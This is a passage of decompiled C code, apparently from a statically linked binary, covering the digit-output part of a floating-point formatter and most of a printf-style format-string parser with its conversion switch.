        }
      }
      if (uVar34 == 0x66) {
        uVar43 = 0x30303030;
        uVar39 = 0x30303030;
        uVar41 = 0x30303030;
        uVar42 = 0x30303030;
        puVar10 = puVar12;
        if (puVar9 <= puVar12) {
          puVar12 = puVar9;
          puVar10 = puVar9;
        }
        do {
          if ((ulong)*puVar12 == 0) {
            pcVar17 = local_60 + 1;
            if (puVar10 == puVar12) {
LAB_0040b061:
              local_60[0] = '0';
              lVar31 = 1;
              pcVar13 = local_60;
            }
            else {
LAB_0040ae7f:
              pcVar13 = acStack_6b + 3;
              uVar23 = (long)pcVar17 - (long)pcVar13;
              if (uVar23 - 1 < 0xf) {
LAB_0040aed8:
                pcVar26 = pcVar17 + -1;
                *pcVar26 = '0';
                if (pcVar13 < pcVar26) {
                  if (((ulong)(pcVar17 + ~(ulong)pcVar13) & 1) != 0) {
                    pcVar26 = pcVar17 + -2;
                    *pcVar26 = '0';
                    if (pcVar26 <= pcVar13) goto LAB_0040af10;
                  }
                  do {
                    pcVar26[-1] = '0';
                    pcVar26 = pcVar26 + -2;
                    *pcVar26 = '0';
                  } while (pcVar13 < pcVar26);
                }
              }
              else {
                uVar19 = uVar23 & 0xfffffffffffffff0;
                pcVar26 = pcVar17;
                if ((uVar23 & 0x10) == 0) goto LAB_0040aec0;
                *(undefined4 *)(pcVar17 + -0x10) = uVar39;
                *(undefined4 *)(pcVar17 + -0xc) = uVar41;
                *(undefined4 *)(pcVar17 + -8) = uVar42;
                *(undefined4 *)(pcVar17 + -4) = uVar43;
                pcVar26 = pcVar17 + -0x10;
                while (pcVar26 != pcVar17 + -uVar19) {
LAB_0040aec0:
                  *(undefined4 *)(pcVar26 + -0x10) = uVar39;
                  *(undefined4 *)(pcVar26 + -0xc) = uVar41;
                  *(undefined4 *)(pcVar26 + -8) = uVar42;
                  *(undefined4 *)(pcVar26 + -4) = uVar43;
                  *(undefined4 *)(pcVar26 + -0x20) = uVar39;
                  *(undefined4 *)(pcVar26 + -0x1c) = uVar41;
                  *(undefined4 *)(pcVar26 + -0x18) = uVar42;
                  *(undefined4 *)(pcVar26 + -0x14) = uVar43;
                  pcVar26 = pcVar26 + -0x20;
                }
                if (uVar19 != uVar23) {
                  pcVar17 = pcVar17 + -uVar19;
                  goto LAB_0040aed8;
                }
              }
LAB_0040af10:
              lVar31 = 9;
            }
            bVar16 = (byte)*param_1;
            pcVar17 = pcVar13;
          }
          else {
            pcVar13 = local_60 + 1;
            uVar23 = (ulong)*puVar12;
            pcVar17 = pcVar13;
            do {
              pcVar17 = pcVar17 + -1;
              *pcVar17 = (char)uVar23 + (char)(uVar23 / 10) * -10 + '0';
              bVar36 = 9 < uVar23;
              uVar23 = uVar23 / 10;
            } while (bVar36);
            if (puVar10 == puVar12) {
              if (pcVar17 == pcVar13) goto LAB_0040b061;
            }
            else if (acStack_6b + 3 < pcVar17) goto LAB_0040ae7f;
            lVar31 = (long)pcVar13 - (long)pcVar17;
            bVar16 = (byte)*param_1;
          }
          if ((bVar16 & 0x20) == 0) {
            FUN_00410c60(pcVar17,lVar31,param_1);
            uVar39 = _DAT_004142a0;
            uVar41 = _UNK_004142a4;
            uVar42 = _UNK_004142a8;
            uVar43 = _UNK_004142ac;
          }
          puVar12 = puVar12 + 1;
        } while (puVar12 <= puVar9);
        if (uVar35 == 0) {
          if (((param_4 & 8) == 0) || ((*param_1 & 0x20) != 0)) goto LAB_0040ab2e;
          FUN_00410c60(&DAT_00413369,1);
LAB_0040af77:
          uVar34 = uVar35 + 9;
        }
        else {
          lVar31 = (long)puVar9 - (long)puVar10;
          if ((long)puVar9 + 1U < (long)puVar10 + 1U) {
            lVar31 = 0;
          }
          puVar10 = (uint *)((long)puVar10 + lVar31 + 4);
          if ((*param_1 & 0x20) == 0) {
            FUN_00410c60(&DAT_00413369,1,param_1);
          }
          if (((int)uVar35 < 1) || (puVar21 <= puVar10)) goto LAB_0040af77;
          pcVar17 = acStack_6b + 3;
          uVar43 = 0x30303030;
          uVar39 = 0x30303030;
          uVar41 = 0x30303030;
          uVar42 = 0x30303030;
          do {
            uVar34 = uVar35;
            uVar23 = (ulong)*puVar10;
            pcVar13 = local_60 + 1;
            if (uVar23 == 0) {
LAB_0040b472:
              uVar23 = (long)pcVar13 - (long)pcVar17;
              pcVar26 = pcVar17;
              if (0xe < uVar23 - 1) {
                uVar19 = uVar23 & 0xfffffffffffffff0;
                pcVar27 = pcVar13;
                if ((uVar23 & 0x10) == 0) goto LAB_0040b4b0;
                *(undefined4 *)(pcVar13 + -0x10) = uVar39;
                *(undefined4 *)(pcVar13 + -0xc) = uVar41;
                *(undefined4 *)(pcVar13 + -8) = uVar42;
                *(undefined4 *)(pcVar13 + -4) = uVar43;
                pcVar27 = pcVar13 + -0x10;
                while (pcVar27 != pcVar13 + -uVar19) {
LAB_0040b4b0:
                  *(undefined4 *)(pcVar27 + -0x10) = uVar39;
                  *(undefined4 *)(pcVar27 + -0xc) = uVar41;
                  *(undefined4 *)(pcVar27 + -8) = uVar42;
                  *(undefined4 *)(pcVar27 + -4) = uVar43;
                  *(undefined4 *)(pcVar27 + -0x20) = uVar39;
                  *(undefined4 *)(pcVar27 + -0x1c) = uVar41;
                  *(undefined4 *)(pcVar27 + -0x18) = uVar42;
                  *(undefined4 *)(pcVar27 + -0x14) = uVar43;
                  pcVar27 = pcVar27 + -0x20;
                }
                if (uVar19 == uVar23) goto LAB_0040b503;
                pcVar13 = pcVar13 + -uVar19;
              }
              pcVar27 = pcVar13 + -1;
              *pcVar27 = '0';
              if (pcVar17 < pcVar27) {
                if (((ulong)(pcVar13 + ~(ulong)pcVar17) & 1) != 0) {
                  pcVar27 = pcVar13 + -2;
                  *pcVar27 = '0';
                  if (pcVar27 <= pcVar17) goto LAB_0040b503;
                }
                do {
                  pcVar27[-1] = '0';
                  pcVar27 = pcVar27 + -2;
                  *pcVar27 = '0';
                } while (pcVar17 < pcVar27);
              }
            }
            else {
              do {
                pcVar13 = pcVar13 + -1;
                *pcVar13 = (char)uVar23 + (char)(uVar23 / 10) * -10 + '0';
                bVar36 = 9 < uVar23;
                uVar23 = uVar23 / 10;
              } while (bVar36);
              pcVar26 = pcVar13;
              if (pcVar17 < pcVar13) goto LAB_0040b472;
            }
LAB_0040b503:
            if ((*param_1 & 0x20) == 0) {
              uVar35 = 9;
              if ((int)uVar34 < 10) {
                uVar35 = uVar34;
              }
              FUN_00410c60(pcVar26,(long)(int)uVar35,param_1);
              uVar39 = _DAT_004142a0;
              uVar41 = _UNK_004142a4;
              uVar42 = _UNK_004142a8;
              uVar43 = _UNK_004142ac;
            }
            puVar10 = puVar10 + 1;
          } while ((puVar10 < puVar21) && (uVar35 = uVar34 - 9, 0 < (int)(uVar34 - 9)));
        }
        if (9 < (int)uVar34) {
          FUN_00409be0(param_1,0x30,uVar34,9);
        }
      }
      else {
        if (puVar21 <= puVar12) {
          puVar21 = puVar12 + 1;
        }
        if ((-1 < (int)uVar35) && (puVar12 < puVar21)) {
          pauVar1 = (undefined1 (*) [16])(local_60 + 1);
          pauVar2 = (undefined1 (*) [16])(acStack_6b + 3);
          auVar40._8_4_ = 0x30303030;
          auVar40._0_8_ = 0x3030303030303030;
          auVar40._12_4_ = 0x30303030;
          puVar10 = puVar12;
          do {
            uVar19 = (ulong)*puVar10;
            iVar5 = (int)uVar23;
            pauVar25 = pauVar1;
            if (uVar19 != 0) {
              do {
                pauVar25 = (undefined1 (*) [16])(pauVar25[-1] + 0xf);
                (*pauVar25)[0] = (char)uVar19 + (char)(uVar19 / 10) * -10 + '0';
                bVar36 = 9 < uVar19;
                uVar19 = uVar19 / 10;
              } while (bVar36);
              if (pauVar25 == pauVar1) goto LAB_0040ab80;
              if (puVar12 == puVar10) goto LAB_0040ab95;
              if (pauVar2 < pauVar25) goto LAB_0040aa08;
              uVar34 = *param_1 & 0x20;
              pauVar14 = pauVar25;
              goto LAB_0040aa99;
            }
LAB_0040ab80:
            local_60[0] = '0';
            pauVar25 = (undefined1 (*) [16])local_60;
            if (puVar12 == puVar10) {
LAB_0040ab95:
              pauVar14 = (undefined1 (*) [16])(*pauVar25 + 1);
              if ((*param_1 & 0x20) == 0) {
                FUN_00410c60(pauVar25,1,param_1);
                auVar40._4_4_ = _UNK_004142a4;
                auVar40._0_4_ = _DAT_004142a0;
                auVar40._8_4_ = _UNK_004142a8;
                auVar40._12_4_ = _UNK_004142ac;
                uVar34 = *param_1 & 0x20;
                if ((param_4 & 8) != 0 || iVar5 != 0) {
                  if (uVar34 != 0) goto LAB_0040ab9f;
                  FUN_00410c60(&DAT_00413369,1,param_1);
                  auVar40._4_4_ = _UNK_004142a4;
                  auVar40._0_4_ = _DAT_004142a0;
                  auVar40._8_4_ = _UNK_004142a8;
                  auVar40._12_4_ = _UNK_004142ac;
                  uVar34 = *param_1 & 0x20;
                }
                goto LAB_0040aa99;
              }
LAB_0040ab9f:
              lVar31 = (long)pauVar1 - (long)pauVar14;
            }
            else {
LAB_0040aa08:
              uVar23 = (long)pauVar25 - (long)pauVar2;
              if (uVar23 - 1 < 0xf) {
LAB_0040aa58:
                pauVar14 = (undefined1 (*) [16])(pauVar25[-1] + 0xf);
                (*pauVar14)[0] = '0';
                if (pauVar2 < pauVar14) {
                  if (((ulong)(*pauVar25 + ~(ulong)pauVar2) & 1) != 0) {
                    pauVar14 = (undefined1 (*) [16])(pauVar25[-1] + 0xe);
                    (*pauVar14)[0] = '0';
                    if (pauVar14 <= pauVar2) goto LAB_0040aa90;
                  }
                  do {
                    pauVar14[-1][0xf] = '0';
                    pauVar14 = (undefined1 (*) [16])(pauVar14[-1] + 0xe);
                    (*pauVar14)[0] = '0';
                  } while (pauVar2 < pauVar14);
                }
              }
              else {
                uVar19 = uVar23 & 0xfffffffffffffff0;
                pauVar14 = pauVar25;
                if ((uVar23 & 0x10) == 0) goto LAB_0040aa40;
                pauVar14 = pauVar25 + -1;
                pauVar25[-1] = auVar40;
                while (pauVar14 != (undefined1 (*) [16])((long)pauVar25 - uVar19)) {
LAB_0040aa40:
                  pauVar14[-1] = auVar40;
                  pauVar14 = pauVar14 + -2;
                  *pauVar14 = auVar40;
                }
                if (uVar19 != uVar23) {
                  pauVar25 = (undefined1 (*) [16])((long)pauVar25 - uVar19);
                  goto LAB_0040aa58;
                }
              }
LAB_0040aa90:
              uVar34 = *param_1 & 0x20;
              pauVar14 = pauVar2;
LAB_0040aa99:
              lVar31 = (long)pauVar1 - (long)pauVar14;
              if (uVar34 == 0) {
                lVar29 = (long)iVar5;
                if (lVar31 < iVar5) {
                  lVar29 = lVar31;
                }
                FUN_00410c60(pauVar14,lVar29,param_1);
                auVar40._4_4_ = _UNK_004142a4;
                auVar40._0_4_ = _DAT_004142a0;
                auVar40._8_4_ = _UNK_004142a8;
                auVar40._12_4_ = _UNK_004142ac;
              }
            }
            puVar10 = puVar10 + 1;
            uVar35 = iVar5 - (int)lVar31;
            uVar23 = (ulong)uVar35;
          } while ((puVar10 < puVar21) && (-1 < (int)uVar35));
        }
        if (0x12 < (int)(uVar35 + 0x12)) {
          FUN_00409be0(param_1,0x30,uVar35 + 0x12,0x12);
        }
        if ((*param_1 & 0x20) == 0) {
          FUN_00410c60(local_1d90,acStack_6b + (3 - (long)local_1d90),param_1);
        }
      }
LAB_0040ab2e:
      if ((((uVar3 ^ 0x20) & 0x120) == 0) && (iVar7 < iVar22)) {
        FUN_00409be0(param_1,0x20,iVar22,iVar7);
      }
      if (iVar22 <= iVar7) {
        iVar22 = iVar7;
      }
      goto LAB_0040a2df;
    }
  }
LAB_0040b5e7:
  iVar22 = -1;
LAB_0040a2df:
  if (local_40 != *(long *)(in_FS_OFFSET + 0x28)) {
    FUN_004027a0();
  }
  return iVar22;
}

// ---- FUN_0040b680 @ 0040b680 ----

int FUN_0040b680(byte *param_1,char *param_2,uint *param_3,long param_4,long param_5)

{
  undefined8 *puVar1;
  bool bVar2;
  int iVar3;
  uint uVar4;
  undefined4 *puVar5;
  long lVar6;
  byte *pbVar7;
  int iVar8;
  uint uVar9;
  uint uVar10;
  uint *puVar11;
  uint *extraout_RDX;
  byte *pbVar12;
  byte *pbVar13;
  ulong uVar14;
  uint uVar15;
  byte bVar16;
  uint uVar17;
  long lVar18;
  ulong uVar19;
  ulong uVar20;
  ulong uVar21;
  int iVar22;
  uint uVar23;
  int iVar24;
  long in_FS_OFFSET;
  bool bVar25;
  ulong local_c0;
  undefined *local_b8;
  ulong local_a0;
  byte *local_78;
  undefined8 uStack_70;
  undefined4 local_64;
  undefined4 local_60;
  undefined1 local_5c [27];
  byte local_41;
  long local_40;
  
  iVar24 = 0;
  local_40 = *(long *)(in_FS_OFFSET + 0x28);
  uVar19 = 0;
  bVar2 = false;
LAB_0040b6d4:
  bVar16 = *param_2;
  iVar24 = iVar24 + (int)uVar19;
  pbVar12 = (byte *)param_2;
  if (bVar16 != 0) {
    do {
      pbVar13 = pbVar12;
      if (bVar16 == 0x25) goto LAB_0040b72d;
      bVar16 = pbVar12[1];
      pbVar12 = pbVar12 + 1;
      pbVar7 = pbVar12;
    } while (bVar16 != 0);
    goto LAB_0040b733;
  }
  if (param_1 != (byte *)0x0) goto LAB_0040b93e;
  lVar18 = 1;
  lVar6 = param_5;
  if (!bVar2) {
LAB_0040c8eb:
    iVar24 = 0;
    goto LAB_0040b93e;
  }
  do {
    param_4 = param_4 + 0x10;
    iVar24 = *(int *)(lVar6 + lVar18 * 4);
    if (iVar24 == 0) goto LAB_0040c88e;
    FUN_004099e0(param_4,iVar24,param_3);
    lVar18 = lVar18 + 1;
    param_3 = extraout_RDX;
  } while (lVar18 != 10);
  goto LAB_0040bdea;
  while( true ) {
    pbVar12 = pbVar12 + 2;
    pbVar7 = pbVar13 + 1;
    pbVar13 = pbVar13 + 1;
    if (*pbVar12 != 0x25) break;
LAB_0040b72d:
    pbVar7 = pbVar13;
    if (pbVar12[1] != 0x25) break;
  }
LAB_0040b733:
  uVar21 = (long)pbVar7 - (long)param_2;
  iVar22 = 0x7fffffff - iVar24;
  if ((long)iVar22 < (long)uVar21) goto LAB_0040ba60;
  if ((param_1 != (byte *)0x0) && ((*param_1 & 0x20) == 0)) {
    FUN_00410c60(param_2,(long)(int)uVar21,param_1);
  }
  uVar19 = uVar21 & 0xffffffff;
  if ((int)uVar21 == 0) {
    iVar8 = (int)(char)pbVar12[1];
    uVar17 = iVar8 - 0x30;
    if (uVar17 < 10) {
      if (pbVar12[2] == 0x24) {
        iVar8 = (int)(char)pbVar12[3];
        pbVar12 = pbVar12 + 3;
        bVar2 = true;
        goto LAB_0040b7c1;
      }
      pbVar12 = pbVar12 + 1;
      uVar17 = 0xffffffff;
LAB_0040b7cd:
      uVar23 = 0;
      do {
        uVar9 = iVar8 - 0x20;
        if ((0x12889U >> (uVar9 & 0x1f) & 1) == 0) {
          if ((char)iVar8 == '*') {
            bVar16 = pbVar12[1];
            if ((int)(char)bVar16 - 0x30U < 10) {
              if (pbVar12[2] != 0x24) {
                if (bVar2) goto LAB_0040b92d;
                pbVar13 = pbVar12 + 1;
                if (param_1 != (byte *)0x0) goto LAB_0040b863;
                local_a0._0_4_ = 0;
                uVar20 = uVar21 & 0xffffffff;
                uVar9 = 0xffffffff;
                goto LAB_0040b8bf;
              }
              pbVar13 = pbVar12 + 3;
              if (param_1 == (byte *)0x0) {
                uVar20 = uVar21 & 0xffffffff;
                bVar2 = true;
                *(undefined4 *)(param_5 + ((long)(char)bVar16 + -0x30) * 4) = 10;
                bVar16 = pbVar12[3];
                goto joined_r0x0040b8ab;
              }
              bVar2 = true;
              uVar9 = *(uint *)(param_4 + ((long)(char)bVar16 + -0x30) * 0x10);
            }
            else {
              if (bVar2) goto LAB_0040b92d;
              uVar20 = uVar21 & 0xffffffff;
              pbVar13 = pbVar12 + 1;
              if (param_1 == (byte *)0x0) goto joined_r0x0040b8ab;
LAB_0040b863:
              pbVar13 = pbVar12 + 1;
              uVar9 = *param_3;
              if (uVar9 < 0x30) {
                puVar11 = (uint *)((ulong)uVar9 + *(long *)(param_3 + 4));
                *param_3 = uVar9 + 8;
              }
              else {
                puVar11 = *(uint **)(param_3 + 2);
                *(uint **)(param_3 + 2) = puVar11 + 2;
              }
              bVar2 = false;
              uVar9 = *puVar11;
            }
            bVar16 = *pbVar13;
            if ((int)uVar9 < 0) {
              uVar23 = uVar23 | 0x2000;
            }
            if ((int)uVar9 < 0) {
              uVar9 = -uVar9;
            }
            uVar20 = (ulong)uVar9;
            goto joined_r0x0040b8ab;
          }
          break;
        }
        pbVar12 = pbVar12 + 1;
        iVar8 = (int)(char)*pbVar12;
        uVar23 = uVar23 | 1 << ((byte)uVar9 & 0x1f);
      } while (iVar8 - 0x20U < 0x20);
      uVar20 = uVar21 & 0xffffffff;
      bVar16 = *pbVar12;
      while (pbVar13 = pbVar12, (int)(char)bVar16 - 0x30U < 10) {
        iVar8 = (int)uVar20;
        if ((0xccccccc < iVar8) || (iVar8 * -10 + 0x7fffffff < (int)(char)(bVar16 - 0x30)))
        goto LAB_0040ba50;
        uVar20 = (ulong)(uint)((int)(char)(bVar16 - 0x30) + iVar8 * 10);
        bVar16 = pbVar12[1];
        pbVar12 = pbVar12 + 1;
      }
    }
    else {
      pbVar12 = pbVar12 + 1;
      uVar17 = 0xffffffff;
LAB_0040b7c1:
      bVar16 = (byte)iVar8;
      if (iVar8 - 0x20U < 0x20) goto LAB_0040b7cd;
      uVar20 = uVar21 & 0xffffffff;
      uVar23 = 0;
      pbVar13 = pbVar12;
    }
joined_r0x0040b8ab:
    if (bVar16 == 0x2e) {
      bVar16 = pbVar13[1];
      uVar10 = (uint)bVar16;
      if (bVar16 == 0x2a) {
        if (((int)(char)pbVar13[2] - 0x30U < 10) && (pbVar13[3] == 0x24)) {
          lVar6 = (long)(char)pbVar13[2] + -0x30;
          if (param_1 == (byte *)0x0) {
            local_a0._0_4_ = 1;
            *(undefined4 *)(param_5 + lVar6 * 4) = 10;
            uVar9 = 0;
          }
          else {
            uVar9 = (uint)*(undefined8 *)(param_4 + lVar6 * 0x10);
            local_a0._0_4_ = ~uVar9 >> 0x1f;
          }
          pbVar13 = pbVar13 + 4;
        }
        else {
          if (bVar2) goto LAB_0040b92d;
          if (param_1 == (byte *)0x0) {
            local_a0._0_4_ = 1;
            uVar9 = 0;
          }
          else {
            uVar9 = *param_3;
            if (uVar9 < 0x30) {
              puVar11 = (uint *)((ulong)uVar9 + *(long *)(param_3 + 4));
              *param_3 = uVar9 + 8;
            }
            else {
              puVar11 = *(uint **)(param_3 + 2);
              *(uint **)(param_3 + 2) = puVar11 + 2;
            }
            uVar9 = *puVar11;
            local_a0._0_4_ = ~uVar9 >> 0x1f;
          }
          pbVar13 = pbVar13 + 2;
        }
      }
      else {
        pbVar13 = pbVar13 + 1;
        if ((int)(char)bVar16 - 0x30U < 10) {
          uVar14 = uVar21 & 0xffffffff;
          do {
            iVar8 = (int)uVar14;
            if (0xccccccc < iVar8) goto LAB_0040bc39;
            iVar3 = (int)(char)((char)uVar10 + -0x30);
            if (iVar8 * -10 + 0x7fffffff < iVar3) {
              if ((int)(char)pbVar13[1] - 0x30U < 10) {
                bVar16 = pbVar13[2];
                goto joined_r0x0040bc37;
              }
              local_a0._0_4_ = 1;
              pbVar13 = pbVar13 + 1;
              uVar9 = 0xffffffff;
              goto LAB_0040b8bf;
            }
            pbVar13 = pbVar13 + 1;
            uVar9 = iVar3 + iVar8 * 10;
            uVar10 = (uint)(char)*pbVar13;
            uVar14 = (ulong)uVar9;
          } while (uVar10 - 0x30 < 10);
          local_a0._0_4_ = 1;
        }
        else {
          uVar9 = 0;
          local_a0._0_4_ = 1;
        }
      }
    }
    else {
      local_a0._0_4_ = 0;
      uVar9 = 0xffffffff;
    }
    goto LAB_0040b8bf;
  }
  goto LAB_0040b765;
  while (pbVar13 = pbVar12 + 2, pbVar12 = pbVar12 + 2, (int)(char)*pbVar13 - 0x30U < 10) {
LAB_0040ba50:
    if (9 < (int)(char)pbVar12[1] - 0x30U) break;
  }
LAB_0040ba60:
  puVar5 = (undefined4 *)FUN_00402840();
  *puVar5 = 0x4b;
LAB_0040b938:
  iVar24 = -1;
  goto LAB_0040b93e;
joined_r0x0040bc37:
  pbVar13 = pbVar13 + 2;
  pbVar12 = pbVar13;
  if (9 < (int)(char)bVar16 - 0x30U) goto LAB_0040bc5c;
LAB_0040bc39:
  pbVar12 = pbVar13 + 1;
  if (9 < (int)(char)pbVar13[1] - 0x30U) goto LAB_0040bc5c;
  bVar16 = pbVar13[2];
  goto joined_r0x0040bc37;
LAB_0040bc5c:
  pbVar13 = pbVar12;
  local_a0._0_4_ = 1;
  uVar9 = 0xffffffff;
LAB_0040b8bf:
  uVar10 = 0;
  while( true ) {
    if (0x39 < (int)(char)*pbVar13 - 0x41U) goto LAB_0040b92d;
    pbVar12 = pbVar13 + 1;
    bVar16 = (&DAT_004140c0)[(long)(int)((int)(char)*pbVar13 - 0x41U) + (ulong)uVar10 * 0x3a];
    if (7 < bVar16 - 1) break;
    uVar10 = (uint)bVar16;
    pbVar13 = pbVar12;
  }
  uVar15 = (uint)bVar16;
  if (uVar15 == 0) goto LAB_0040b92d;
  if (uVar15 == 0x1b) {
    if (uVar17 != 0xffffffff) goto LAB_0040b92d;
    if (param_1 == (byte *)0x0) goto switchD_0040c4e9_caseD_5;
  }
  else if (uVar17 == 0xffffffff) {
    if (param_1 == (byte *)0x0) goto LAB_0040c8eb;
    FUN_004099e0(&local_78,bVar16,param_3);
  }
  else {
    if (param_1 == (byte *)0x0) {
      *(uint *)(param_5 + (long)(int)uVar17 * 4) = uVar15;
      goto switchD_0040c4e9_caseD_5;
    }
    puVar1 = (undefined8 *)(param_4 + (long)(int)uVar17 * 0x10);
    local_78 = (byte *)*puVar1;
    uStack_70 = puVar1[1];
  }
  uVar17 = (uint)uVar20;
  if ((*param_1 & 0x20) != 0) goto LAB_0040b938;
  bVar16 = *pbVar13;
  iVar8 = (int)(char)bVar16;
  if ((uVar10 != 0) && ((bVar16 & 0xf) == 3)) {
    iVar8 = (int)(char)(bVar16 & 0xdf);
  }
  if ((uVar23 & 0x2000) != 0) {
    uVar23 = uVar23 & 0xfffeffff;
  }
  uVar15 = (uint)uVar21;
  uVar4 = uVar15;
  switch(iVar8) {
  case 0x41:
  case 0x45:
  case 0x46:
  case 0x47:
  case 0x61:
  case 0x65:
  case 0x66:
  case 0x67:
    if (((int)uVar9 < 0) && ((uint)local_a0 != 0)) goto LAB_0040ba60;
    uVar17 = FUN_00409d00(param_1,uVar20 & 0xffffffff,uVar9,uVar23,iVar8);
    uVar19 = (ulong)uVar17;
    if (uVar17 == 0xffffffff) goto LAB_0040ba60;
    goto LAB_0040b765;
  default:
    local_c0 = (long)&local_40 - (long)param_2;
    if ((long)local_c0 <= (long)(int)uVar9) goto LAB_0040c5f3;
    goto LAB_0040be19;
  case 0x43:
    if (local_78 != (byte *)0x0) {
      local_64 = SUB84(local_78,0);
      uVar19 = 0xffffffffffffffff;
      local_60 = 0;
      uVar9 = 0xffffffff;
      local_78 = (byte *)&local_64;
LAB_0040c195:
      pbVar13 = local_78;
      uVar14 = 0;
      pbVar7 = local_78;
      do {
        if (*(int *)pbVar7 == 0) break;
        iVar8 = FUN_00410120(local_5c);
        if (iVar8 < 0) goto LAB_0040b938;
        if (uVar19 - uVar14 < (ulong)(long)iVar8) break;
        uVar14 = uVar14 + (long)iVar8;
        uVar19 = (ulong)(int)uVar9;
        pbVar7 = pbVar7 + 4;
      } while (uVar14 < uVar19);
      if (0x7fffffff < uVar14) goto LAB_0040ba60;
      uVar15 = (uint)uVar14;
      bVar25 = (int)uVar17 <= (int)uVar15;
      if ((uVar23 & 0x12000) == 0 && !bVar25) {
        FUN_00409be0(param_1,0x20,uVar20 & 0xffffffff,uVar14 & 0xffffffff);
        if (uVar14 == 0) goto LAB_0040c688;
        bVar25 = false;
      }
      else {
        uVar19 = uVar20 & 0xffffffff;
        if (uVar14 == 0) goto LAB_0040c63f;
      }
      uVar19 = 0;
      do {
        if (*(int *)pbVar13 == 0) break;
        iVar8 = FUN_00410120(local_5c);
        uVar19 = uVar19 + (long)iVar8;
        if (uVar14 < uVar19) break;
        pbVar13 = pbVar13 + 4;
        if ((*param_1 & 0x20) == 0) {
          FUN_00410c60(local_5c,(long)iVar8,param_1);
        }
      } while (uVar19 < uVar14);
      uVar19 = uVar20 & 0xffffffff;
      uVar21 = uVar14;
LAB_0040c63f:
      uVar17 = (uint)uVar19;
      uVar15 = (uint)uVar21;
      if ((((uVar23 ^ 0x2000) & 0x12000) == 0) && (!bVar25)) {
        FUN_00409be0(param_1,0x20,uVar19 & 0xffffffff,uVar21 & 0xffffffff);
      }
      goto LAB_0040c688;
    }
    goto LAB_0040c453;
  case 0x53:
    uVar19 = (ulong)(int)uVar9;
    if (uVar19 != 0) goto LAB_0040c195;
    bVar25 = uVar17 == 0;
    uVar19 = uVar20;
    if (((uVar23 & 0x12000) != 0) || (bVar25)) goto LAB_0040c63f;
    FUN_00409be0(param_1,0x20,uVar20 & 0xffffffff,0);
LAB_0040c688:
    if ((int)uVar15 <= (int)uVar17) {
      uVar15 = uVar17;
    }
    uVar19 = (ulong)uVar15;
LAB_0040b765:
    if (iVar22 < (int)uVar19) goto LAB_0040ba60;
    goto switchD_0040c4e9_caseD_5;
  case 0x58:
  case 0x78:
    if (local_78 != (byte *)0x0) {
      uVar17 = uVar23 & 8;
      bVar16 = (byte)iVar8 & 0x20;
      goto LAB_0040c11a;
    }
LAB_0040c3a3:
    pbVar13 = (byte *)&local_40;
    local_b8 = &DAT_0041336b;
    break;
  case 99:
LAB_0040c453:
    local_41 = (byte)local_78;
    uVar23 = uVar23 & 0xfffeffff;
    local_a0 = 1;
    param_2 = (char *)&local_41;
    local_b8 = &DAT_0041336b;
    uVar9 = 1;
    local_c0 = 1;
    goto LAB_0040be40;
  case 100:
  case 0x69:
    if (-1 < (long)local_78) {
      if ((uVar23 & 0x800) == 0) {
        if ((uVar23 & 1) == 0) {
          local_b8 = &DAT_0041336b;
        }
        else {
          uVar4 = 1;
          local_b8 = &DAT_0041336d;
        }
      }
      else {
        uVar4 = 1;
        local_b8 = &DAT_0041336c;
      }
      goto LAB_0040bfe5;
    }
    local_78 = (byte *)-(long)local_78;
    uVar4 = 1;
    local_b8 = &DAT_0041336b;
    goto LAB_0040bfee;
  case 0x6d:
    puVar5 = (undefined4 *)FUN_00402840();
    param_2 = (char *)FUN_00402890(*puVar5);
    goto LAB_0040c3d2;
  case 0x6e:
    switch((ulong)uVar10) {
    case 0:
      *(int *)local_78 = iVar24;
      break;
    case 1:
    case 2:
    case 6:
    case 7:
      *(long *)local_78 = (long)iVar24;
      break;
    case 3:
      *(short *)local_78 = (short)iVar24;
      break;
    case 4:
      *local_78 = (byte)iVar24;
    }
    goto switchD_0040c4e9_caseD_5;
  case 0x6f:
    pbVar13 = (byte *)&local_40;
    for (pbVar7 = local_78; pbVar7 != (byte *)0x0; pbVar7 = (byte *)((ulong)pbVar7 >> 3)) {
      pbVar13 = pbVar13 + -1;
      *pbVar13 = ((byte)pbVar7 & 7) + 0x30;
    }
    if (((uVar23 & 8) != 0) && (lVar6 = (long)&local_40 - (long)pbVar13, (int)uVar9 <= lVar6)) {
      uVar9 = (int)lVar6 + 1;
      local_b8 = &DAT_0041336b;
      break;
    }
LAB_0040c167:
    local_b8 = &DAT_0041336b;
    break;
  case 0x70:
    iVar8 = 0x78;
    uVar17 = 8;
    uVar10 = 0x10;
    if (0xf < uVar9) {
      uVar10 = uVar9;
    }
    bVar16 = 0x20;
    uVar9 = uVar10;
    if (local_78 == (byte *)0x0) goto LAB_0040c3a3;
LAB_0040c11a:
    pbVar13 = (byte *)&local_40;
    pbVar7 = local_78;
    do {
      pbVar13 = pbVar13 + -1;
      uVar10 = (uint)pbVar7;
      pbVar7 = (byte *)((ulong)pbVar7 >> 4);
      *pbVar13 = (&DAT_004140b0)[uVar10 & 0xf] | bVar16;
    } while (pbVar7 != (byte *)0x0);
    if (uVar17 == 0) goto LAB_0040c167;
    local_b8 = &DAT_0041336b + (iVar8 >> 4);
    uVar4 = 2;
    break;
  case 0x73:
    param_2 = (char *)local_78;
    if (local_78 == (byte *)0x0) {
      param_2 = "(null)";
    }
LAB_0040c3d2:
    if ((int)uVar9 < 0) {
      lVar6 = FUN_0040dc20(param_2,0x7fffffff);
      pbVar13 = (byte *)param_2 + lVar6;
      if (*pbVar13 != 0) goto LAB_0040ba60;
    }
    else {
      lVar6 = FUN_0040dc20(param_2,(long)(int)uVar9);
      pbVar13 = (byte *)param_2 + lVar6;
    }
    uVar20 = uVar20 & 0xffffffff;
    local_c0 = (long)pbVar13 - (long)param_2;
    uVar9 = (uint)lVar6;
    uVar23 = uVar23 & 0xfffeffff;
    if ((long)(int)uVar9 < (long)local_c0) {
LAB_0040be19:
      local_b8 = &DAT_0041336b;
      local_a0 = local_c0 & 0xffffffff;
      uVar9 = (uint)local_c0;
    }
    else {
LAB_0040c5f3:
      local_a0 = (ulong)uVar9;
      local_b8 = &DAT_0041336b;
    }
    goto LAB_0040be40;
  case 0x75:
    local_b8 = &DAT_0041336b;
LAB_0040bfe5:
    if (local_78 == (byte *)0x0) {
      pbVar13 = (byte *)&local_40;
      break;
    }
LAB_0040bfee:
    pbVar13 = (byte *)&local_40;
    pbVar7 = local_78;
    do {
      pbVar13 = pbVar13 + -1;
      *pbVar13 = (char)pbVar7 + (char)(byte *)((ulong)pbVar7 / 10) * -10 + 0x30;
      bVar25 = (byte *)0x9 < pbVar7;
      pbVar7 = (byte *)((ulong)pbVar7 / 10);
    } while (bVar25);
  }
  param_2 = (char *)&local_40;
